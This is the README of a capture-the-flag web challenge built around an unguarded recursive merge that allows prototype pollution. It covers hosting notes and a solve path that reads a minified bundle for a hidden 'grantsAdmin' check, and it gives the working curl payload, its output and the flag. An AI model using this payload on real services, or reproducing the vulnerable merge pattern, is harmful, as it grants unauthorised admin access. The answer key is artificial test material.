# config-merge

A settings API with a classic unguarded recursive merge — prototype
pollution (web). The RE half: the exact property name a hidden
admin-check reads (`grantsAdmin`, not anything guessable) only shows up
in the shipped, "minified" server bundle at `/bundle.js`.

## Running it

Now a SvelteKit + Tailwind app (see `../../DEPLOYMENT.md`) — the merge
logic itself is unchanged, in `src/lib/server/merge.js`.

```bash
npm install   # from challenges/ root, first time
npm run dev   # inside this directory
```

For a production-shaped run (matching how this actually needs to be
hosted — see the deployment note below):

```bash
npm run build && node build/index.js
```

## Solve path (verified against the built adapter-node server, not just dev mode)

1. `GET /bundle.js` — a deliberately terse/minified copy of the actual
   merge + admin-check logic. Reading it tells you two things a normal
   visitor wouldn't otherwise know: the merge function walks into
   `__proto__` with no guard, and `whoami()`'s admin check reads
   `ctx.grantsAdmin === true` off a fresh `{}` — meaning anything on
   `Object.prototype` leaks into it.
2. Pollute `Object.prototype` through the merge endpoint:

```
$ curl -s -X POST http://localhost:3010/api/settings -H "Content-Type: application/json" \
    -d '{"__proto__":{"grantsAdmin":true}}'
{"ok":true,"cfg":{}}
$ curl -s http://localhost:3010/api/whoami
{"admin":true,"flag":"flag{prot0_p0llut10n_g0es_gl0b4l}"}
```

## Deployment note: this needs a persistent process, not serverless

This uses `@sveltejs/adapter-node`, not `adapter-vercel` like most of
the other sites. The pollution lives on `Object.prototype` in process
memory — it only carries over from the `/api/settings` POST to the
`/api/whoami` GET if **the same process** handles both requests.
Vercel's serverless functions don't guarantee that (a cold start between
requests gets a fresh process with a clean `Object.prototype`, silently
breaking the intended solve path). Deploy this one to somewhere with a
real long-running process instead — Render's free tier is what the
architecture plan assumes.

## A note on the merge function's own failure mode

Sending an **object** (not a scalar) nested under `__proto__` — e.g.
`{"__proto__":{"foo":{"bar":1}}}` — causes genuine infinite recursion in
the underlying merge function once `Object.prototype` starts inheriting
its own polluted properties back onto itself. That's a real, well-known
failure mode of naive prototype-pollution-vulnerable merges, not
specific to this challenge — a depth cap (8 levels) was added purely so
one player's malformed payload can't crash the shared server for
everyone else attempting the (unaffected) intended scalar-payload solve
path.

## TODO (organizer)

- [ ] Deploy somewhere real, update `site_url` in the hub's `content.ts`
- [ ] Consider restarting the process between events/teams if you want
      a clean `Object.prototype` per team — pollution here is
      process-global and persists across requests/teams on a shared
      deployment
